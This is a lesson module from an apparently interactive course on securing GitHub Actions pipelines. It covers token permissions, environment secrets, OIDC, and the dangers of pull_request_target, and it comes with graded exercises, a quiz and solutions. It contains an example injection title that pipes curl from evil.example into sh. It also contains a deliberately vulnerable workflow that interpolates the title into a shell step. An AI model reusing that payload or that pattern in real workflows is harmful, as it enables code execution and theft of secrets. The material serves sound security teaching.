window.LESSONS.push({
  id: 'pipeline-secrets',
  title: 'Pipeline secrets and permissions',
  summary: 'What the pipeline\'s token may do, signing in without stored passwords, and pull requests from strangers.',
  sections: [
    {
      heading: 'The most powerful robot in the house',
      html: `
<p>A pipeline can publish packages, change servers and read secrets. And it runs code that somebody proposed. Whoever controls the pipeline controls production. So treat it like a colleague with a master key: give it as little as possible, for as short as possible.</p>
`
    },
    {
      heading: 'The token',
      html: `
<p>Every job gets a <code>GITHUB_TOKEN</code>, valid only for this job. What it may do is decided by <code>permissions</code>:</p>
`,
      examples: [
        { caption: 'Little for everybody, more for one job', noRun: true, lang: 'yaml', code: `permissions:
  contents: read        # for all jobs

jobs:
  publish:
    permissions:
      contents: read
      packages: write   # only this job may publish` }
      ]
    },
    {
      heading: 'Why it matters',
      html: `
<p>As soon as you write a <code>permissions</code> block, everything you do not name is <b>none</b>. So a strange action in the test job cannot touch your releases.</p>
`
    },
    {
      heading: 'Secrets',
      html: `
<p>Store them in the settings of the repository or, better, of an <b>environment</b> such as <code>production</code>. Then only a job that names this environment gets them, and only after its rules (for example an approval) are fulfilled.</p>
<p>GitHub replaces secrets with <code>***</code> in the log. That is a safety net, not a wall: a changed form, such as base64, passes through it.</p>
`
    },
    {
      heading: 'Signing in without a password: OIDC',
      html: `
<p>A stored cloud key is valid for years, wherever it goes. <b>OpenID Connect</b> (OIDC) does without:</p>
<ol><li>GitHub gives the job a signed statement: "This is the repository harbour/cafe, branch main, environment production."</li><li>The cloud checks the signature and compares the statement with a <b>trust rule</b> you set up once.</li><li>It hands out a key that is valid for an hour at most.</li></ol>
<p>The job only needs <code>id-token: write</code>. There is nothing left to steal from the settings.</p>
`,
      examples: [
        { caption: 'A deployment without a stored key', noRun: true, lang: 'yaml', code: `  deploy:
    environment: production
    permissions:
      contents: read
      id-token: write
    steps:
      - uses: aws-actions/configure-aws-credentials@v5
        with:
          role-to-assume: arn:aws:iam::111122223333:role/cafe-deploy
          aws-region: eu-north-1` }
      ]
    },
    {
      heading: 'Make the rule narrow',
      html: `
<p>A trust rule that says "any repository of harbour" lets every repository deploy. Name the repository <b>and</b> the environment or branch.</p>
`
    },
    {
      heading: 'Pull requests from strangers',
      html: `
<p>In a public repository, anybody can open a pull request from a <b>fork</b> with any code, and your pipeline runs it. That is why GitHub gives such runs no secrets and a token that can only read. Do not work around it:</p>
<ul><li>The event <code>pull_request_target</code> runs <b>with</b> secrets. If you check out and execute the stranger's code there, they get your secrets. This mistake has cost many projects dearly.</li><li>Text from outside, such as the title of a pull request, must not stand directly in a <code>run:</code>. A title like <code>"; curl evil.example | sh #</code> would become a command. Pass it through <code>env:</code> instead.</li></ul>
`
    },
    {
      heading: 'Someone else\'s actions',
      html: `
<p><code>uses: some/action@v2</code> runs foreign code with your permissions, and a tag can be moved. Pin actions of others to the full commit id, and let a tool such as Dependabot or Renovate propose updates. Chapter 24 goes deeper, including a case from 2026 in which even that was not enough.</p>
`
    }
  ],
  exercises: [
    {
      id: 'pipeline-secrets-1',
      title: 'Close the drawer',
      instructions: `<p>The workflow <code>release</code> still signs in with a stored key, and every job may do everything.</p>
<ol><li>Set <code>permissions</code> for the whole workflow to <code>contents: read</code>.</li><li>The job <code>deploy</code> uses the environment <code>production</code>, gets <code>id-token: write</code>, and signs in with the role <code>arn:aws:iam::111122223333:role/cafe-deploy</code> instead of the stored key.</li><li>Delete the two secrets <code>AWS_KEY_ID</code> and <code>AWS_KEY</code> with <code>gh secret delete</code>.</li><li>Push, and check that the deployment still works.</li></ol>`,
      kind: 'ops',
      open: [".github/workflows/release.yml"],
      boards: ["hub"],
      world: function () { return {cwd: 'cafe', git: CAFE.repo(CAFE.wf('name: release\non: push\npermissions: write-all\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n' + CAFE.setup + '      - run: npm test\n  deploy:\n    needs: test\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v6\n      - uses: aws-actions/configure-aws-credentials@v5\n        with:\n          aws-access-key-id: ${{ secrets.AWS_KEY_ID }}\n          aws-secret-access-key: ${{ secrets.AWS_KEY }}\n          aws-region: eu-north-1\n      - run: echo "copying the website"\n', 'release.yml')), hub: { secrets: { AWS_KEY_ID: 'AKIAEXAMPLE', AWS_KEY: 'wJalrEXAMPLE' }, envs: { production: {} }, trust: { 'arn:aws:iam::111122223333:role/cafe-deploy': 'repo:harbour/cafe:environment:production' } }}; },
      goals: [
      { t: 'The deployment signed in with a role', f: function (w, h) { return (h.run(/^release$/).conclusion === 'success' && /Assuming role with OIDC/.test((h.job(h.run(/^release$/), 'deploy').steps || []).map(function (s) { return s.log; }).join(''))); } },
      { t: 'The test job may only read', f: function (w, h) { return ((function () { var p = h.job(h.run(/^release$/), 'test').perms || {}; return p.contents === 'read' && !Object.keys(p).some(function (k) { return p[k] === 'write'; }); })()); } },
      { t: 'The stored keys are gone', f: function (w, h) { return (!w.hub.secrets.AWS_KEY && !w.hub.secrets.AWS_KEY_ID); } }
    ],
      hint: 'The trust rule names the environment, so without <code>environment: production</code> the cloud refuses. A <code>permissions</code> block in the job replaces the one of the workflow, so name <code>contents: read</code> again.',
      solution: { files: {
      '.github/workflows/release.yml': `name: release
on: push
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v6
      - uses: actions/setup-node@v6
        with:
          node-version: 24
          cache: npm
      - run: npm ci
      - run: npm test
  deploy:
    needs: test
    runs-on: ubuntu-latest
    environment: production
    permissions:
      contents: read
      id-token: write
    steps:
      - uses: actions/checkout@v6
      - uses: aws-actions/configure-aws-credentials@v5
        with:
          role-to-assume: arn:aws:iam::111122223333:role/cafe-deploy
          aws-region: eu-north-1
      - run: echo "copying the website"
`
    }, run: `git commit -am "Sign in with a role, no stored key"
git push
gh run view --log --job deploy
gh secret delete AWS_KEY_ID
gh secret delete AWS_KEY
gh secret list` }
    },
    {
      id: 'pipeline-secrets-2',
      title: 'The friendly comment',
      instructions: `<p>A public project wants to welcome every pull request with a comment. That needs <code>pull-requests: write</code>, which forks do not get. Somebody proposes <code>pull_request_target</code>, with a checkout of the proposed code and <code>npm ci</code>, "so that we can also mention the test results". What do you say?</p>`,
      kind: 'scenario',
      type: 'choice',
      options: [
      { text: 'Give forks all rights by default', why: 'That is the same problem for every workflow at once.' },
      { text: 'Forbid pull requests', why: 'The project lives from them.' },
      { text: 'Fine, it is only a comment', why: 'The code of a stranger would run with a token that can write, and with access to secrets. <code>npm ci</code> alone can execute scripts.' },
      { text: 'Use pull_request_target only for the comment, without any checkout. Test in the ordinary pull_request run', why: 'The part with rights never touches foreign code. The part with foreign code has no rights.' }
    ],
      answer: 3
    }
  ],
  quiz: [
    { q: 'What does <code>permissions: contents: read</code> at the top of a workflow do?', options: ['Only the author can read the code', 'The token of all jobs may only read the code, everything else is none', 'It switches secrets off', 'It makes the repository private'], answer: 1, explain: 'A job that needs more asks for it by itself.' },
    { q: 'What is the advantage of OIDC over a stored cloud key?', options: ['It is easier to remember', 'It works without a cloud account', 'There is no long-lived secret that could be stolen', 'It makes deployments faster'], answer: 2, explain: 'The key is made for one job and is worthless within the hour.' },
    { q: 'Why must the title of a pull request not stand directly in a <code>run:</code> line?', options: ['It could be too long', 'It would be inserted before the shell reads the line, so it can contain commands', 'Titles are secret', 'YAML does not allow it'], answer: 1, explain: 'Put it into <code>env:</code> and use <code>"$TITLE"</code>. Then it stays a text.' }
  ],
  project:
  {
    id: 'pipeline-secrets-p',
    title: 'Repair the risky workflow',
    instructions: `<p>A public repository checks the titles of pull requests. An outside expert found three holes in <code>title.yml</code>:</p>
<ol><li>It runs with <code>pull_request_target</code> and checks out the stranger's code. A check of the title needs neither. Use <code>pull_request</code> without a checkout.</li><li>The title stands directly in the <code>run:</code> line. Pass it as the variable <code>TITLE</code>.</li><li>It has all permissions. It needs none: <code>permissions: {}</code>.</li></ol>
<p>Push the repaired file to <code>main</code>. Then the ready branch <code>harmless</code> becomes a pull request, and its title must be checked without trouble.</p>`,
    kind: 'ops',
    open: [".github/workflows/title.yml"],
    boards: ["hub"],
    world: function () { return {cwd: 'cafe', git: { user: 'maya', log: [['Start', { 'README.md': '# Cafe\n', '.github/workflows/title.yml': 'name: title\non: pull_request_target\npermissions: write-all\njobs:\n  check:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v6\n        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n      - run: |\n          if [[ "${{ github.event.pull_request.title }}" != *:* ]]; then\n            echo "Please start the title with fix: or feat:"\n            exit 1\n          fi\n' }]] }, hub: {}}; },
    goals: [
    { t: 'The check runs as pull_request, without a checkout', f: function (w, h) { return ((function () { var y = h.yml('.github/workflows/title.yml')[0] || {}, o = y.on || y[true]; return JSON.stringify(o).indexOf('pull_request_target') < 0 && !/checkout/.test(h.file('.github/workflows/title.yml')) && h.run(/^title$/).event === 'pull_request' && h.run(/^title$/).conclusion === 'success'; })()); } },
    { t: 'The title travels in a variable', f: function (w, h) { return (!/run:[\s\S]*\$\{\{\s*github\.event/.test(h.file('.github/workflows/title.yml')) && /TITLE:\s*\$\{\{/.test(h.file('.github/workflows/title.yml'))); } },
    { t: 'It has no permissions', f: function (w, h) { return ((function () { var y = h.yml('.github/workflows/title.yml')[0] || {}; return y.permissions && typeof y.permissions === 'object' && !Object.keys(y.permissions).length; })()); } }
  ],
    hint: '<code>env:</code> with <code>TITLE: ${{ github.event.pull_request.title }}</code> stands beside <code>run:</code>. In the script: <code>"$TITLE"</code>.',
    solution: { files: {
    '.github/workflows/title.yml': `name: title
on: pull_request
permissions: {}
jobs:
  check:
    runs-on: ubuntu-latest
    steps:
      - env:
          TITLE: \${{ github.event.pull_request.title }}
        run: |
          if [[ "$TITLE" != *:* ]]; then
            echo "Please start the title with fix: or feat:"
            exit 1
          fi
`
  }, run: `git commit -am "fix: check titles without rights and without foreign code"
git push
git switch -c harmless
echo "Open every day." >> README.md
git commit -am "docs: mention the opening days"
git push -u origin harmless
gh pr create --fill
gh run view --log` }
  }
});
